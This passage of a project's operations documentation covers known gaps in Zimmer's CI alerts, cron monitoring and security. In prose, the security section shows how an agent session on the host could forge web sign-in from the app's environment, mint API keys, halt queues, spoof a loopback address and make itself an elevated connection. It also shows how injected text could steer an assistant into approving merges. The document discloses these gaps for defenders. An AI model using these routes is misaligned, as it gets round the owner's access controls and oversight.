`scripts/tailnet-reap-node.sh` skips cleanup when `TS_API_CLIENT_ID` / `TS_API_CLIENT_SECRET` are
unset, so the MagicDNS name drifts to `zimmer-staging-1`, `-2`, … The health check compensates by
trying every online peer with that name — so it works, and you accumulate dead nodes. What changed is
the silence: the script now emits `::warning::` annotations naming the drift and the two secrets that
would stop it, on the unset path and on a failed token exchange alike.

Fixed in [#123](https://github.com/tadasant/zimmer/issues/123).

### The CI-failure alert can't be exercised from a PR

`alert-ci-failure.yml` posts main-branch CI failures to Slack. `workflow_run` only ever triggers
from the copy of the file on the **default branch**, so the listener cannot be exercised from a PR:
editing it on a branch changes nothing until it merges, and the first real proof that it fires is
the first failure on `main` afterwards. `workflow_dispatch` is wired up on it to cover the other
half — that Slack delivery itself works — without waiting for a genuine breakage.

Its `name:` is also load-bearing. `workflows: ["*"]` matches *every* workflow in the repo, including
the alert itself, so the job's `if:` excludes it by comparing against the literal string
`'CI failure alert'`. **Rename the workflow without updating that literal and it starts alerting on
itself.** (The literal is deliberate: `github.workflow` would be the tidier-looking test, but if it
ever resolved to the *triggering* workflow's name the test would become `A != A` and the alert would
silently stop firing forever. A loud failure beats a silent one.)

### A job cut off at its time budget is never alerted on

`timed_out` in `alert-ci-failure.yml`'s allowlist does not catch a job that hits its own `timeout-minutes`. GitHub concluded such a run `cancelled`, twice, on [run 41991046159](https://github.com/tadasant/zimmer/actions/runs/41991046159), even though `all-checks-pass` failed. That was a pull request. On `main` the same cut-off would page nobody and would not reach the re-run script, which is inferred, because no such run on `main` has been seen. `ios-ui-tests.yml` records the same thing costing four days of post-merge coverage.

The `ios-ui-tests.yml` shards are the likely place for it: each grows with every UI test class added to it, up to a budget of 75 minutes. The `ios_smoke` job grows with every UI test file a pull request touches, but it runs on pull requests only, where the failed check is seen.

### A queued run that never starts is never alerted on

`alert-ci-failure.yml` fires on an allowlist of conclusions (`failure`, `startup_failure`,
`timed_out`) rather than on "not `success`", because `ci.yml` sets `cancel-in-progress` and a
*cancelled* run must not page anyone.

That leaves one real hole. If GitHub never gives a job a runner, the run doesn't fail — it
queues, and GitHub cancels it after ~24h with `conclusion: cancelled`, which is the same
conclusion a deliberate cancel produces. So the alert is silent for exactly the outage it is most
often imagined to cover. A run given up sooner, with "The job was not acquired by Runner", does
conclude `failure` and is handled (see below). Noticing that CI has gone quiet is still a human
job.

### A hosted macOS runner shortage reddens `main` for up to three hours

The `ios` job and TestFlight's `upload` run on GitHub-hosted `xcode-27`, and every job that boots a
simulator (`ios_smoke`, the `ios-ui-tests.yml` shards, the CarPlay drill) on `macos-26`. Both are macOS arm64, and GitHub is sometimes short of macOS arm64 capacity. A job that
waits about 15 minutes without a runner is given up by GitHub, and nothing in this repo can change
that wait. The run concludes `failure` even though no code is wrong. The job itself shows as
`cancelled`, like a superseded one; the annotation "The job was not acquired by Runner of type
hosted even after multiple attempts" is what tells them apart. `all-checks-pass` fails the run too,
deliberately, because the iOS build did not run.

This is GitHub's capacity, not the account's concurrency limit. On 2026-11-17, while TestFlight's
`upload` sat without a runner for two 15-minute waits, at most three macOS jobs ran on the account
at once (the free plan allows five), Linux jobs got runners within seconds, and a pull request's
macOS jobs were picked up while `upload` was still waiting.

`alert-ci-failure.yml` re-runs such a run, and re-runs it again while runners are all it lost, for
up to 170 minutes, so `#alerts` hears only when a re-run fails for real or the shortage outlasts
that ([CI failure alerts](/operate/deploying/#ci-failure-alerts)). Until a re-run passes, `main`
shows red, and for TestFlight no build ships. On a pull request nothing re-runs automatically:
`gh run rerun <id> --failed`. A flaky real failure that happens to sit beside a lost runner gets
one free retry and may never page.

A runner GitHub loses mid-job ("The hosted runner lost communication with the server") takes the
job's log and artifacts with it, so nothing says what the job was doing when it went. The listener
re-runs it once; a second loss pages without saying why either. GitHub's annotation reads the same
whether its host failed or the job starved the runner of memory or CPU, so a change that makes a job
starve its runner only some of the time gets the same free retry and may never page.

### The UI tests run on iOS 26, and TestFlight ships an iOS 27 SDK build

Every job that boots a simulator runs on `macos-26`, with Xcode 26 and an iOS 26 simulator. On the
`xcode-27` image `20261216.0451` a booted simulator keeps the runner overloaded
([runner-images#15553](https://github.com/actions/runner-images/issues/15553)): in
[run 50970064981](https://github.com/tadasant/zimmer/actions/runs/50970064981) every UI shard ran out
its time or lost its runner, twice. The `ios` job still archives the app with the iOS 27 SDK on every
pull request, and `testflight.yml` uploads that build, so it is compiled and never driven. A layout or
behavior that iOS 27, or linking against its SDK, changes is first seen on a phone. One such crash,
in the deployment switcher, was caught by a UI shard while the shards ran on iOS 27
([#1680](https://github.com/tadasant/zimmer/pull/1680)); on iOS 26 they would not have seen it.

The UI tests drive a debug build: `ios/bin/ui-test` builds the ZimmerKit package unoptimised, like the
app that links it, for every run but the CarPlay drill. CI compiles the optimised release build in the `ios` job but never runs it, so a bug
that only optimisation exposes, outside what the drill drives, would first show in TestFlight.

The app and its UI tests must also compile with the iOS 26 SDK. An iOS 27-only symbol, even behind
`if #available`, fails these jobs unless a compile-time check keeps it out.

To go back once GitHub ships a fixed image, change `runs-on` in `ios_smoke` and in the `ui-test`
shards to `xcode-27`, and dispatch `ios-ui-tests.yml` on the branch more than once: the stall is
intermittent.

### The trigger-poll liveness alarm depends on Redis, and fails quiet

`TriggerPollerLivenessCheckJob` decides whether the Slack or GitHub poller has stalled by reading a
heartbeat each poller writes to `Rails.cache` (Redis) through `PollerHeartbeat`. When the heartbeat
is **missing** — a cache flush, a Redis outage, or a gap longer than `PollerHeartbeat::TTL` (7 days)
— the check cannot date the absence, so it seeds a fresh baseline and stays quiet rather than paging
on something it can't distinguish from a first boot. A genuine stall is still caught one cycle later
(the seed itself goes stale and the next check pages), but a Redis outage silences the alarm for as
long as it lasts.

This is the conservative trade: the alternative — paging on any missing key — turns every deploy and
cache flush into a false page, and a liveness alarm nobody trusts is worse than one with a known
hole. It fails quiet, not loud. The same Redis dependency already underlies
`SystemHealthMonitorJob`'s streak, so a Redis outage degrades that whole family together.

### The stranded-rows page has one path, and the sweep cannot tell it was dropped

`WorkBacklog::LivenessSweep` pages `#alerts` through GlitchTip and nothing else. Every page opens
its own issue, and the report line is logged at WARN, so the
[log-errors Grafana rule](/operate/observability/#an-error-record-is-the-alert-that-can-fire-twice)
does not page a second time. The cost is that nothing else carries the page. If Sentry is not
initialized, or GlitchTip drops the event (the SDK sends in the background and does not report
failure), no page goes out. The sweep still stamps the rows as paged (`stranded_paged_at`), so it
says nothing more about them until a new row strands, the count climbs a band, or the oldest row
doubles in age. The standing count stays readable on the Issues view and in `get_work_backlog`, and a
GlitchTip outage is visible in its own right. But this alert does not page it.

The [decision digest](/operate/work-backlog/#the-decision-digest) does not close this. It covers the
reminder for held rows, on a separate path, and a digest failure is logged at ERROR, which trips the
Grafana rule instead.

### A lapsed hold on a row already paged for does not page by itself

A hold lapses when the decision digest stops renewing it. When the cause is a push that reached no
device, the digest has already logged an ERROR that pages, so since
[#1592](https://github.com/tadasant/zimmer/issues/1592) the sweep does not page the lapse again on a
row it has already paged for. A digest that stops for a reason that logs nothing, such as a cron
entry that disappears, therefore has no page of its own. Its rows return to Stranded on the Issues
view with their original age, and the population's next rung of the reminder ladder (1, 2, 4, 8, 16…
weeks of the oldest row's age) is the next page. The same is true when the digest's ERROR does not
fire: it is throttled to once per `CADENCE` through `Rails.cache`, so with Redis unavailable it logs
WARN, which does not page. And a hold that lapses because the sweep could not re-read the row's
evidence, while pushes are still delivered, logs no ERROR at all. A lapse on a row no page has covered
still pages.

### The decision digest knows a push was accepted, not that it was read

A digest counts as delivered when a push service accepts it for at least one device. Nothing says a
person saw it. One old browser subscription that still accepts pushes is enough to keep every hold
renewing with no page, for as long as it keeps accepting them, and renewal has no ceiling. A decision
nobody answers is pushed every week indefinitely. That is the design: it stays in front of the owner
and does not go quiet, but nothing escalates it.

An iOS device counts too, and the iOS push carries no reasons and opens the app rather than the Issues
view. If iOS is the only device reached, the owner is told decisions are waiting but not which, and
the holds renew anyway. Counting it was deliberate: the alternative pages a phone-only owner every
week for a reminder that reached them.

The Issues view is the full list up to its limit of 50 rows, with one exception: a hold a moving PR has
suspended is in the digest and not on that view until the PR lands.

### A cron manager that stops inside a live worker is not paged on

The "Cron schedule stale" page comes from `SystemHealthMonitorJob`, which is itself a cron job. If
the worker's cron manager stops enqueuing everything while the worker process stays up and keeps
its heartbeat, the monitor stops being enqueued too, so it cannot report the stop. The worker
heartbeat rule does not fire either, because the worker is alive. The readings stay correct:
`/health`, `GET /api/v1/health`, `get_system_health` and `/health/export_diagnostics` are served by
the web process, and every key reads `stale` there. But nothing pages until someone looks.

GoodJob's cron gives each key its own task chain and reschedules the next tick before enqueuing
the current one, so a failure on one key is the likely shape, and the monitor does catch that one.
Closing the whole-manager case needs a check that runs outside the worker. The obs collector already
scrapes `/health/export_diagnostics`, so a Grafana rule over a count of stale keys would do it, but
the collector and its rules live in `tadasant-internal`, not here.

### A single tick cron fails to enqueue runs a grace late, and a second one pages a whole cadence late

GoodJob does not retry a cron enqueue or catch up a missed tick, so a transient database error at
exactly 16:00 leaves a 4-hourly key with no job for that tick
([#1288](https://github.com/tadasant/zimmer/issues/1288)). `SystemHealthMonitorJob` puts it back:
a key with nothing holding its slot that owes exactly one witnessed tick gets it re-enqueued, with
the tick's own `cron_at`, on the first check that finds it stale (see
[the page](/operate/background-jobs/#a-sweep-that-stops-is-noticed-cron-freshness)). Three edges
remain. The recovered job runs one grace late (two hours for a 4-hourly or daily key), because
that is when the key is first judged stale, so a key offset from its neighbours to spread load
(`claude_code_update` at 06:00, `cert_expiry_monitor` at 07:00) runs beside them that once. The
recovery is offered once: a key whose newest row was itself a recovery is not recovered again, so
a key whose cron task died for good pages after its *second* lost tick rather than its first. For
a daily key that is a page 26 hours after the first miss instead of 2, with the first day's job
run late in between. And a recovered row is recognised by being created a whole grace after its
`cron_at`, which holds only while GoodJob's `cron_graceful_restart_period` stays unset. Only keys
whose interval is longer than their grace qualify. A faster key that loses one tick catches up on
its own next tick and never reads stale for it, and one that has missed several is stopped, not
lost, and pages.

Two blunter edges are in the safe direction. Enabling or disabling *any* cron key in the GoodJob
dashboard resets every key's lower bound, since GoodJob keeps all the switches in one settings row.
That delays every key's next possible finding by up to its grace. And an owed tick counts only if
another configured key's row carries the same fire time, so a tick the cron manager fired while
every other key's enqueue also failed is excused rather than counted.

### A cron key's history reaches back 24 hours, and no further

🟡 `CronFreshness` answers "has this key been running" over `HISTORY_WINDOW` (24 hours), which is
short of the question that produced [#584](https://github.com/tadasant/zimmer/issues/584) — *has it
been running since it deployed*. `good_jobs` retains fourteen days, so the rows are there; the
window is a cost choice, because reading all fourteen days on every `/health` render and every
two-minute monitor tick means scanning ~320,000 rows instead of ~23,000. A stop older than a day is
therefore only readable from the GoodJob dashboard at `/jobs`, which an agent session has no route
to.

Three edges sit inside the window itself. Two understate: a key with no tick at all *before* the
window has its leading edge left unmeasured, so a stop that began before the window and ended inside
it is understated rather than guessed at; and a key whose interval is longer than the window (a weekly
entry, say) has at most one tick in it and gets no history verdict at all, whatever it did. One
overstates, for the day after a deploy: the allowance a gap is judged against is one interval plus
grace from the schedule *as it is now*, so a key whose cadence a deploy just tightened (daily to
every 30 minutes, say) still carries yesterday's perfectly normal 24-hour gap inside the window and
reads `stopped_in_window` against the new 30m + 30m allowance until that gap ages out. It is
reported, never paged, and it is true that the key was silent that long — the reading is only wrong
about whether that was a fault.

A dashboard toggle is deliberately not an excuse here, unlike for the live rule. GoodJob keeps every
key's switch in one settings row, so a key switched off for six hours and back on reads as "stopped
and recovered" — which it did.

Nor is a held slot. The live rule does not count ticks a singleton refused while its copy waited or
ran ([#1190](https://github.com/tadasant/zimmer/issues/1190)), but the history reads only the gaps
between rows. A `*/10` singleton that sat 50 minutes behind a backed-up lane therefore reads as
"stopped and recovered" against its 40-minute allowance, when what stopped was the lane.

### The docs guardrail does not look in the image's `tmp/`

🟡 `scripts/assert-docs-excluded.sh` — the check that keeps the documentation site out of the
published image, described in [The docs never ship in the image](/operate/deploying/#the-docs-never-ship-in-the-image) —
skips the top-level `tmp/` and `log/` of whatever tree it is pointed at. It has to: those are the
directories a running test suite scribbles scratch directories into, and one vanishing mid-walk
makes `find` exit non-zero and reddens the guardrail over an unrelated race.

For the build-context audit that is free, because `.dockerignore` excludes `/tmp/*` and `/log/*`
from the context anyway. For the `Dockerfile` assertion, which runs against `/rails` in the built
image, it is a real if narrow blind spot: `/rails/tmp` there holds whatever the build's own `RUN`
steps left behind (`assets:precompile` writes `tmp/cache`), so a `RUN` step that wrote a copy of the
docs into `/rails/tmp` would ship uncaught.

Nothing walks through that hole today, and it is the same class of gap as the `ADD`-from-a-URL and
`COPY --from`-an-outside-image routes the deploying page already names: all three need a deliberate
`Dockerfile` edit, which is a reviewed change, rather than the silent `.dockerignore` drift the
guardrail exists to catch.

---

## Security

### Web sign-in is off by default, so a stock deployment has no login (and the sharp edge that follows)

🔴 A stock deployment has no login screen. For a [single circle of trust](/intro/philosophy/), the
network perimeter is the authentication boundary (see [Auth overview](/auth/overview/)). Zimmer's own
Terraform puts the app on a Tailscale tailnet with port 80 closed at the DigitalOcean firewall.
[Web sign-in](/auth/web-sign-in/) adds a second wall behind it: Google Workspace sign-in limited to
your domains, then an authenticator code. It is opt-in, and stays off until a deployment sets
`ZIMMER_WEB_AUTH_GOOGLE_CLIENT_ID`.

Until then the sharp edge is real and load-bearing. Expose port 80 and there is no second wall
anywhere: an anonymous visitor gets every session transcript, `/settings`, `/inference` (including the
OAuth login flow), the GoodJob dashboard, the `/supervisor` admin panel, the API keys page, and the
destructive `POST /health/*` actions.

Three of those carry the most blast radius:

- The **`/supervisor` Administrate panel** renders `mcp_oauth_credentials`,
  `mcp_oauth_pending_flows` and `x_oauth_credentials` as *editable* resources, and
  `x_oauth_credentials.access_token` / `.refresh_token` are among the fields it puts in an edit
  form. The MCP credential secrets are masked: the panel says whether each is set and takes a
  replacement, but never renders the stored value. Some credential columns are held back from the panel entirely, each listed
  in its dashboard's `DELIBERATELY_OMITTED` with the reason written next to it, among them
  `claude_accounts.oauth_config` (the plaintext Anthropic and OpenAI tokens the whole fleet runs on),
  `runtime_login_attempts.pasted_code` and `api_keys.token_digest`.
- **`/settings/api_keys`** mints full-API keys and revokes any key, including the one the fleet's
  sessions share.
- The **mutating `POST /health/*` actions** (`cleanup_processes`, `retry_sessions`, `archive_old`,
  `enter_queue_recovery_mode`, `run_post_deploy_tasks`, `discard_queued_jobs`,
  `reschedule_queued_jobs`) terminate processes, rewrite session rows in bulk, discard queued jobs,
  and halt the fleet's demand-side job queues. `Api::V1::HealthController` requires an API key for
  the same actions and the MCP `action_health` tool requires the `health` tool group. Without web
  sign-in, the web buttons require nothing.

Until 2026-09-13 those three sat behind one shared HTTP Basic password
([#42](https://github.com/tadasant/zimmer/issues/42),
[#312](https://github.com/tadasant/zimmer/issues/312),
[#371](https://github.com/tadasant/zimmer/issues/371)). It was removed so that the whole web UI has
one auth posture, and [the next section](#the-web-ui-does-not-keep-agent-sessions-out) is the cost.

There is no per-user authorization in `sessions_controller.rb`, and that is the design rather than a
gap: no owner column, nothing for a policy object to compare. Web sign-in decides who gets in, not
what they may do once inside; everyone it lets in sees everything. The six
`# TODO: Add proper authorization checks` comments that used to imply otherwise are now a single
explicit note at the top of the class explaining why there is nothing to check
([#44](https://github.com/tadasant/zimmer/issues/44)). What is above is the perimeter model itself.

### The web UI does not keep agent sessions out

🔴 The perimeter argument answers an *external* caller. It does not answer one that is already
inside, and **agent sessions run on the production host**, inside the tailnet, on the same box that
serves these routes.

That is measured, not assumed. From inside an ordinary agent session on `zimmer-production`, a
read-only `GET https://zimmer.tadasant.com/health` answers `200` and renders the dashboard, as does
`GET http://100.120.55.4/up` against the tailnet address. So any session can, with a `curl` and no
credential:

- post `enter_queue_recovery_mode`, halting `pollers`, `triggers`, `inference`, `maintenance` and
  `default` for the whole fleet, with no `health` tool group and no API key;
- open the MCP and X token columns in `/supervisor`'s edit forms, and change them;
- mint a full-API key on `/settings/api_keys`, or revoke the key every other session shares.

CSRF is not a fence against it. `verify_authenticity_token` does run on these routes, but the token
and the session cookie are both in the response to an anonymous `GET`, so getting past it takes two
requests rather than one. The same exposure applies to every member of the tailnet.

[Web sign-in](/auth/web-sign-in/), when a deployment turns it on, does not change this. A session's
casual `curl` meets `/login`, but a session runs as the same user, in the same container, as the
Rails app: it can read `SECRET_KEY_BASE` and forge the encrypted sign-in cookie. `CliSpawnEnv` keeps
it out of the session's own environment, but the app's `/proc/<pid>/environ` is readable by the same
user. Web sign-in keeps out the tailnet and the open internet. Keeping out the
host's own sessions needs process isolation, which Zimmer has only behind a flag that is off by
default ([per-session uids](#per-session-uids-are-opt-in-and-claude-code-only); see also [agents run unsandboxed](#agents-run-unsandboxed-on-the-app-host)). The rest of this section is
what stays open either way.

The HTTP Basic password that used to guard these three surfaces closed this door, because it was the
one credential sessions did not hold: `CliSpawnEnv` cleared it from every process it spawned. It never
closed the other two. The same `/health` capability is on `POST /api/v1/health/*` behind `API_KEYS`,
and on `POST /mcp` behind `API_KEYS` plus a `tool_groups` value the *caller* supplies in the query
string. An agent session holds a valid `API_KEYS` entry two ways: `ZIMMER_PROD_API_KEY` is in its
process environment, and its own `.mcp.json` carries the same key in an `X-API-Key` header for the
self-session server. `API_KEYS` itself is cleared from the session's environment, and is still
readable from the app's process by the same user (unless the session runs under its own uid). Either
way it holds the shared key, so tool-group gating keeps these actions out of the tools a session is
handed, not out of its reach.

Halting the demand-side queues stays loud and self-healing whoever fires it: entry, extension and
exit each emit their own page, and the TTL auto-exits. The one thing to know is that halting
`pollers` also stops `SystemHealthMonitorJob`, so *backlog* alerting is quiet for the duration.

### `/health/export_diagnostics` trusts the request's origin, not a credential

🟡 With web sign-in on, `GET /health/export_diagnostics` still answers without a cookie when the
request's `remote_ip` is the host's loopback. A client-sent `Forwarded` header, which could
otherwise name it, is dropped before Rails reads the address
([StripClientAddressHeaders](/operate/deploying/)). The
fleet-telemetry collector runs on the host as a systemd unit, holds no Zimmer credential, and the
production deploy fails if it cannot parse this endpoint (#1251). The public edge cannot pass as
the host, because the Cloudflare edge appends the client's public address, which is the one Rails
resolves. Agent sessions cannot either, because Caddy writes their docker-bridge address.

An address is still weaker than a credential in one place. kamal-proxy publishes `:8080` on every
interface, so a tailnet peer that connects there directly, skipping Caddy, controls
`X-Forwarded-For` and can claim `127.0.0.1`. Tailscale ACLs decide who that is, the same exposure
[the client-address reasoning](/operate/deploying/#2-the-tunnels-origin-is-httplocalhost8080-kamal-proxy-not-caddy)
already names. Closing it means the deploy handing the collector a credential and the collector
reading an API-key route.

### A section that never returns hides every section but the queues

🟡 `/health/export_diagnostics` runs [one section thread per web
process](/operate/observability/#the-health-report-the-probes-read). Statements are cancelled after four
seconds, but something outside the database that never returns would hold that thread until the process
restarts, and every report until then would wait out its six seconds and carry `system_health` alone. The heartbeat and queue series
keep working; the security counts stop, and each report logs a WARN naming what it left out.

### Security counts undercount rather than block

🟡 The [security counts](/operate/observability/#security-counts-on-the-health-surface) live in
Redis, buffered in each process's memory for up to ten seconds first. A Redis outage or flush loses
what it held, and a flush that fails during an outage drops its counts. A process that exits loses
whatever it had not flushed, which on a deploy is at most ten seconds of counts. The report reads
zeros for what it lost, and an alert on a rise in failures stays quiet for that stretch. That is
the trade for never putting Redis in front of a request.

`max_networks_per_credential` and `max_calls_per_credential` survive a short outage in which
Redis keeps its data, because a process retries what it could not write, but they are maxima and say nothing about the credentials below the
top one. The `API_KEYS` entry every agent session shares usually makes the most calls, so a copied
key that stays quieter than that does not move the call count. The same holds for networks: a copy
shows only once its credential passes the most widely used one. A thief on the owner's own network adds
no network, and a phone moving between networks adds several. The report cannot name the credential
either, so the next step is the request log, which prints each accepted key's name and grant's id. The
network count stops at 64, and a process that sees more than 256 credentials in one five-minute bucket
leaves the rest out.

`web_sign_ins_by_stage` is a pair of totals, not a record of each sign-in. `completed` counts the
sign-in cookies Zimmer sent, and nothing records whether the browser kept one, so one person signing in
on several browsers reads the same as one browser that keeps losing its cookie. `started` is not proof
of a person: it takes no credential, so a script that submits the login form raises it, and a
double-click counts twice. A sign-in that straddles the window's edge, or a deploy, can show one side
without the other. One that succeeded keeps `completed` above zero for up to an hour, so an outage that
begins right after it is seen that much later, and an outage nobody tries to sign in during moves
neither count.

They also see only what reaches a controller. A request refused by middleware first (host
authorization, a request Rack cannot parse) is not in `responses_by_surface_and_status_class`, and
neither is anything Caddy, kamal-proxy or the edge refuses before Rails. An Action Cable connection
refused for having no sign-in never reaches a controller either, so it is not a response; it is
counted under `web_cable` in the auth failures instead. One refused for its `Origin` header is
refused by Action Cable before the sign-in check and is in neither. A signed-out page load that the
sign-in wall redirects to `/login`, or answers with a bare 401, counts as a `web` response but not
as an auth failure: having no cookie is not a wrong credential. The window is bucketed, so
"the last hour" is 55 to 60 minutes depending on where in the current five-minute bucket the
report is read.

### Web sign-in trades re-checks for long sessions

🟡 [Web sign-in](/auth/web-sign-in/) is tuned so its owner rarely sees the login page, and that has
costs:

- **Google is asked once, then not for months.** The sign-in cookie rolls for 90 days from last use.
  Suspending a Google account, or removing someone from the Workspace, does not sign them out of
  Zimmer. Deleting their row at `/supervisor/web_identities`, or taking their domain out of
  `ZIMMER_WEB_AUTH_ALLOWED_DOMAINS`, does, on their next request.
- **Zimmer cannot see Google's own 2-Step Verification.** Google's ID tokens do not reliably carry
  `amr`. That is why the default second factor is Zimmer's own TOTP. With
  `ZIMMER_WEB_AUTH_SECOND_FACTOR=google`, whether a second factor happened at all is up to the
  Workspace policy.
- **TOTP can be phished.** A page that convincingly fakes Zimmer's code prompt can relay a code
  within its 30-second window. Passkeys would resist that, and are not built.
- **The secret store can reset the second factor.** `ZIMMER_WEB_AUTH_SECOND_FACTOR_RESET_BEFORE` is
  the no-shell recovery path for a lost authenticator and lost recovery codes. Whoever can write the
  store, plus whoever holds the Google account, can use it. The same writer can take the wall down
  by removing the client ID.
- **An authenticator entry's name is fixed when it is added.** The entry names the deployment's host
  as it was at setup. Entries set up before Zimmer named the host read just `Zimmer:you@example.com`,
  and an entry keeps its old host if the base URL later changes. Setting up a new authenticator gives
  the current name.
- **The authenticator secret is plaintext in the database,** like [every other
  credential](#nothing-is-encrypted-at-rest). `/supervisor` does not render it.
- **A store outage pauses new sign-ins.** A process keeps the configuration it last read, and one
  that boots during the outage uses the last copy in `Rails.cache`, minus the client secret, so
  existing sign-ins carry on and new ones wait. A process with neither (a fresh deployment, or Redis
  down too) answers 503 on every browser page until the store answers. This applies even when the
  wall is off, on a deployment that has configured a Parameter Store. The machine paths do not read
  this configuration at all.
- **It does not keep out agent sessions on the same host.** See
  [the section above](#the-web-ui-does-not-keep-agent-sessions-out).
- **Google takes only `https` redirect URIs,** apart from `localhost`. A deployment reachable only at
  a plain-HTTP tailnet name needs an HTTPS name before it can turn web sign-in on.
- **An agent driving the production UI in a browser meets the wall too.** There is no sign-in route
  for automated UI driving yet ([#220](https://github.com/tadasant/zimmer/issues/220)). Local dev
  servers, where the wall is off, are unaffected.

### Connecting to /mcp over OAuth

🟡 [Zimmer's authorization server](/auth/mcp-authorization-server/) has these known edges.

**It issues nothing while web sign-in is off.** A token must name a person from an allowed domain, and
with [web sign-in](/auth/web-sign-in/) off there is no person to name, so every authorization request
ends on "Sign in to Zimmer first".

**A token reaches every tool on `/mcp`.** Both [levels](/auth/mcp-authorization-server/#relay-only-or-acts-on-my-behalf)
reach the same tools; the second scope changes what a message means, not what it can do. A Claude.ai
connector you approve can do anything an `api` key can do on `/mcp`, including archiving sessions
and halting queues through the `health` group. Narrowing it is up to the URL you paste
(`?tool_groups=`), and the client can change that URL. The exception is a
[built-in quick-router-only app](/auth/mcp-authorization-server/#built-in-quick-router-only-apps), which
sees `quick_router` alone. There is no way to give a *registered* client that narrowing: it is a
property of a built-in client, set in code. And it narrows the client, not the router: a
quick-router-only token cannot read a session, but the router it starts can, and with `sync: true` it
can be asked to report what it read.

**A native app cannot get past Cloudflare Access on its own.** Behind the
[Cloudflare edge](/operate/deploying/#optional-cloudflare-edge), Access refuses a quick-router-only
app's discovery, token and `/mcp` calls with a `401` before Zimmer sees them. Only Zimmer's own iOS app
has an edge sign-in. The deployment has to open a way through at the edge. Tadas's deployment opens the
sign-in paths, and serves `/mcp` on a separate hostname that admits only a pinned device certificate.
The alternatives are opening `/mcp` in Access too, or resolving the domain to the tailnet on the phone.
See [Reaching Zimmer](/extend/native-app-quick-router/#reaching-zimmer).

**A shortcut or script cannot use the native app's route.** The certificate's private key lives in the
phone's Secure Enclave, and only the app that made it can use it. An iOS Shortcut's *Get Contents of
URL* cannot present a client certificate, so the MCP hostname refuses it. To call Zimmer from a Shortcut
through that route, the app that holds the certificate has to expose an App Intent and make the call
itself.

**A native app's screen contents leave the phone as the app captured them.** `screen_context` is
fenced and marked as data in the router's prompt, but Zimmer does not redact it: whatever the screen
showed is stored in the session's prompt and seen by the router. Keeping a sensitive screen's contents
out is the app's job.

**Whatever steers an elevated assistant can speak as you.** On a connection that acts on your behalf,
every `follow_up`, queued message, `start_session` or `quick_router` prompt its client sends is
recorded as your own message, and a merge gate may read it as your approval. The assistant's model
writes those words. A web page, an email, a PR body, or a session's status summary it reads aloud can
steer it into sending "merge it", and Zimmer records that as yours. There is no confirmation step, no
read-back, no cap on volume, and no way to dispute a recorded message. The connection stays elevated
until you lower or revoke it. The provenance names the connection, so a reader can weigh an
`assistant` message differently from one typed into the web UI, but nothing does that weighing for
them. Lowering the connection to relay only on Settings → API keys takes effect on its next call.

**An elevated connection whose approver is not on the roster records nothing, and says nothing.** The
author is the roster row matching the approving email. With no such row, the connection's messages
record nothing. A session it started is genesis `api`, so its empty record still reads as an
affirmative absence rather than as a gap. Add the email to that person's row at `/supervisor/users`.

**Any signed-in browser can raise any connection.** The level buttons on Settings → API keys do not
check that the person clicking is the one who approved the connection. In a single circle of trust
that is one person, but a second person signed in could make someone else's connection speak as them.

**An agent session on the host can make itself an elevated connection.** Approving a connection, or
raising one, is a browser action behind web sign-in. A session's shell can forge that sign-in (see
[the web UI does not keep agent sessions out](#the-web-ui-does-not-keep-agent-sessions-out)), and so
can approve a client with **acts on my behalf** and then send messages recorded as yours. The same
hole already lets it post a follow-up the web UI records as yours, so this adds another route
through it rather than a new hole.

**Registration is open.** Anyone who can reach the host can register a client at `/oauth/register`,
with no rate limit. A registration without a consent is pruned after seven days. A metadata document
is fetched only for a signed-in person from an allowed domain, so the set of people who can make
Zimmer fetch a URL is the set who could approve a connection anyway.

**A withdrawn metadata document does not end a connection.** The token endpoint does not fetch the
document again, so a client whose publisher pulls the document keeps refreshing until it is revoked on
Settings → API keys.

**An access token outlives the checks that would refuse its refresh.** Removing a domain from the
allowlist, or revoking a person's web sign-in, stops the next *refresh*. An access token already
issued keeps working for the rest of its lifetime, an hour by default. Revoking the connection is
immediate.

**A spent refresh token replayed within 60 seconds is refused but does not revoke the connection.**
The window lets a client refresh twice at once without ending its own connection. The cost is that a
stolen refresh token, replayed inside that minute, does not trip the replay alarm.

**A spent refresh token is answered while no pair it bought has been used.** That is how a client
that lost the answer to its own refresh (a phone suspended mid-request) keeps its connection. The
cost: a stolen *spent* refresh token, presented while the real client has not yet used its new pair,
gets a live pair and trips no alarm. The two pairs then race. The first one used retires the other,
and a retired pair is refused but never revokes the connection, so a thief who wins the race is not
caught by the loser either. The window is as long as the real client sits on an unused pair: for
the iOS app, which uses a pair as soon as it gets one, it is milliseconds. For a client that
refreshes and then idles, it is as long as it idles.

**Nothing sweeps expired rows on a schedule.** Expired codes are deleted when the next code is
issued, and a connection's expired tokens when it next refreshes. A connection that stops refreshing
keeps its last few token rows until it is revoked.

**Codes are not traced to the tokens they produced.** OAuth 2.1 suggests revoking the tokens a code
issued when that code is presented a second time. Zimmer refuses the second presentation and stops
there. PKCE is what stops a stolen code from being redeemed.

### Transcript redaction is defense in depth, not a guarantee

🟡 `TranscriptRedactor` runs on every transcript as it is read, before anything is stored, rendered or
archived (see [Transcripts](/sessions/transcripts/)). It catches the credentials Zimmer itself issues by
exact value, and credentials with a recognizable shape by pattern. Neither tier is complete, and the
gap is worth naming precisely:

- **A secret with no shape that Zimmer never issued is not caught.** A password an agent read out of
  someone else's config file, the body of an `op read`, a session cookie captured during browser
  automation, an API key a user pasted into a prompt. There is no pattern for "arbitrary high-entropy
  string" here on purpose — one would shred ordinary output and destroy the debugging value that is the
  reason transcripts exist at all.
- **The known-value tier is only as fresh as its sources.** It rebuilds at most once a minute, and if
  the Parameter Store is unreachable it degrades to the shape patterns and logs a warning rather than
  failing the poll. A credential rotated seconds ago can pass through unredacted.
- **The generic name-then-value rule over-redacts sometimes.** `api_key: your_api_key_here` in a README
  an agent read gets scrubbed. That is the intended direction of the trade, but it does mean a redacted
  span is not proof a real credential was there — which is why a shape match now says
  `[REDACTED:MATCH:…]` rather than naming a credential the redactor never confirmed.
- **A lowercase passphrase after a bare `secret=` or `token=` is no longer redacted.** Those two nouns
  name a *resource* far more often than a value (`--secret=NAME`, `?secret=NAME`), so after them the
  rule declines anything shaped like a public identifier — lowercase, three or more short
  word-segments. A diceware passphrase has that exact shape. It is the residual cost of
  [session 6512](https://zimmer.tadasant.com/sessions/6512), where the old behaviour blanked a Secret
  Manager resource name out of a command and left a human unable to run it. The narrowing is confined
  to those two nouns: `password=`, `passphrase=`, `client_secret=` and `api_key=` are unchanged, and a
  UUID, a hex key or a mixed-case value still redacts after `secret=` and `token=` too.
- **An UPPER_SNAKE value of short words after a bare `secret=` or `token=` is not redacted either.**
  Secrets are commonly named after the environment variable they feed
  (`strad-staging-ADMIN_BOOTSTRAP_TOKEN`), and redacting that name made a walkthrough's
